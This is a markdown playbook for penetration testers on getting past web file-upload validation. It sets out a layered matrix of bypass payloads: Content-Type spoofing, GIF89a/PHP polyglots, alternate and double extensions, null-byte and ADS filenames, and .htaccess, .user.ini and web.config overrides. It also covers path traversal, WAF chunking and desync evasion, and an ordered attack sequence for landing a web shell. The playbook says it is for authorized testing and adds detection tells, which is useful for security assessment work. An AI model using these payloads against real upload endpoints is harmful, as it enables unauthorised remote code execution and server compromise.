# File Upload Bypass Playbook — `godmode-file-upload`

Full validation-bypass matrix. **Authorized testing only.** Each technique is tied to the control it defeats and what it leaves in logs. Peel **one layer at a time** so you know which check each trick beats — a combined payload that fails tells you nothing.

---

## 0. Learn the layers first

Upload a plain `benign.txt`, then probe each control independently:

```text
shell.php                      -> does the EXTENSION check fire?
shell.php + Content-Type:image/png  -> is it a CONTENT-TYPE check?
GIF89a; + <?php ?> as shell.php -> is it a MAGIC-BYTE / content sniff?
valid 1x1 png + appended code  -> is there a DIMENSION / re-encode step?
re-request the stored file     -> acceptance vs EXECUTION
```

---

## 1. Client-side validation

| Defeats | How |
|---|---|
| JS extension/size check in the browser | Intercept the POST in Burp and edit the filename/body; or disable JS. The server never saw the UI. |

Leaves: an ordinary request the WAF sees as normal. Client-side checks never count.

---

## 2. Content-Type / MIME allow-list

```text
# Spoof the declared type
Content-Type: image/png        (also image/jpeg, image/gif, application/octet-stream)
# Send TWO Content-Type headers in the part — WAF reads one, parser the other
Content-Type: image/png
Content-Type: application/x-php
# Omit Content-Type entirely (some validators default-allow)
# Mismatch the boundary-declared type vs the sniffed body
```

Leaves: Content-Type that disagrees with the file extension or the sniffed bytes — a strong detection signal.

---

## 3. Magic-byte / content-sniff checks

```text
# Prepend a valid signature, put code after it (polyglot)
GIF89a;<?php ... ?>            \xFF\xD8\xFF + EXIF comment code       %PDF-1.5 + <?php ?>
# getimagesize()/finfo pass on the header; the PHP engine still runs the trailing code
# For strict parsers: embed code in a real metadata segment (exiftool -Comment=...)
```

Leaves: image magic bytes immediately followed by `<?php` / `<%` / `<script` in stored content — YARA/AV catches this.

---

## 4. Extension filters

### Deny-list (blocks `.php` etc.)

```text
Alternate executable ext:   .phtml .phar .pht .php5 .php7 (PHP) | .cer .ashx .asmx (ASP) | .jspx .jsw (JSP)
Case variation:             .pHp .PHP .Php   (case-sensitive list, case-insensitive FS/handler)
Trailing chars:             shell.php.   shell.php%20   shell.php%00.png   shell.php;.png   shell.php:.jpg (ADS)
Double extension:           shell.php.png   shell.png.php   shell.jpg.php
Dot-heavy / encoded:        shell.php......   shell%2ephp
Multipart confusion:        duplicate filename= params, newline in filename
```

### Allow-list (only `.jpg/.png/...` accepted)

The extension is fixed, so **change how the server interprets it**:

```text
.htaccess   ->  AddType application/x-httpd-php .png        (Apache, if AllowOverride permits)
.user.ini   ->  auto_prepend_file=shell.png                (PHP-FPM, even with .htaccess disabled)
web.config  ->  handler mapping for *.png -> php-cgi        (IIS)
Polyglot    ->  valid .png whose body is parsed as script in a later context (SVG, phar, office macro)
Parser RCE  ->  a valid-but-malicious image that exploits the thumbnailer/converter itself
```

Leaves: a config file (`.htaccess`/`.user.ini`/`web.config`) appearing in an upload directory — file-integrity monitoring should alert.

---

## 5. Size / dimension / re-encode defenses

```text
Dimension cap:   keep a valid small image header (1x1 or declared small) so getimagesize() passes, append code.
Re-encoding:     the app resaves the image and strips your payload -> pivot:
                 - parser RCE (the resize step itself is the sink)
                 - SVG active content (not raster re-encoded the same way)
                 - a non-image type the pipeline doesn't touch (PDF, archive, docx)
                 - metadata that survives re-encode (some EXIF fields are preserved)
```

---

## 6. Filename / path controls

```text
Traversal:   ../  ..%2f  ..%252f  ....//  ..\  (Windows)   absolute /var/www/html/shell.php
Overwrite:   target a cron/config/webroot file by name
Length:      overlong filename to truncate a suffix the server appends (".jpg" dropped)
```

---

## 7. Upload content scanning (does the scanner inspect at all?)

The test is coverage, not evasion. Use the EICAR anti-malware test file (a harmless string every AV engine
detects by design) and record which upload paths store it unscanned:

```text
eicar.txt                       -> baseline: should be rejected or quarantined
eicar.txt inside test.zip       -> does the scanner unpack archives?
zip inside zip (2-3 levels)     -> nesting depth limit
password-protected zip          -> unscannable containers accepted?
same file via chunked/resumable upload or a second upload API (mobile, import, S3 presigned URL)
```

A variant that is stored and later served is the finding ("scanner skipped archives / alternate path"). Never
upload real malware or try to make malicious content undetectable; remediation is scanning every path, rejecting
unscannable containers and limiting nesting.

---

## 8. Front-end / WAF delivery tricks

```text
- Chunked Transfer-Encoding or content-type confusion so the WAF doesn't reassemble the multipart body.
- Oversized junk padding before the file part to exceed the WAF's inspection size limit.
- HTTP/2->HTTP/1 request desync to smuggle the upload past the front-end filter (see godmode-request-smuggling).
- Send the file as a different encoding/transport than the WAF models (base64 JSON field vs multipart).
```

Cross-surface WAF evasion is in `godmode-waf-bypass`.

---

## 9. Suggested attack order (unknown defenses)

```text
shell.php
 -> Content-Type: image/png
 -> GIF89a; + <?php ?>  (magic + polyglot)
 -> .phtml / .phar / alt handler ext
 -> .pHp / trailing dot|space|null|ADS / double ext
 -> .htaccess / .user.ini / web.config  (allow-list defeat)
 -> SVG onload / SVG XXE  (active content / server-side parse)
 -> traversal filename  (write-location control)
 -> parser RCE  (ImageMagick/Ghostscript/libvips, matched to version)
At each step: re-request the stored file. Acceptance is not execution.
```

---

## Detection note (for the report)

Every bypass leaves tells: Content-Type↔extension mismatch, image magic bytes followed by code, executable/config files in upload dirs, archive extraction creating files outside the target dir, delegate/convert commands spawned by the web user, and new `.php/.aspx/.jsp` under `/uploads/`. Tie the bypass you used to what the client's upload validation, WAF, AV, and FIM did or didn't catch — a silent success *is* the finding.
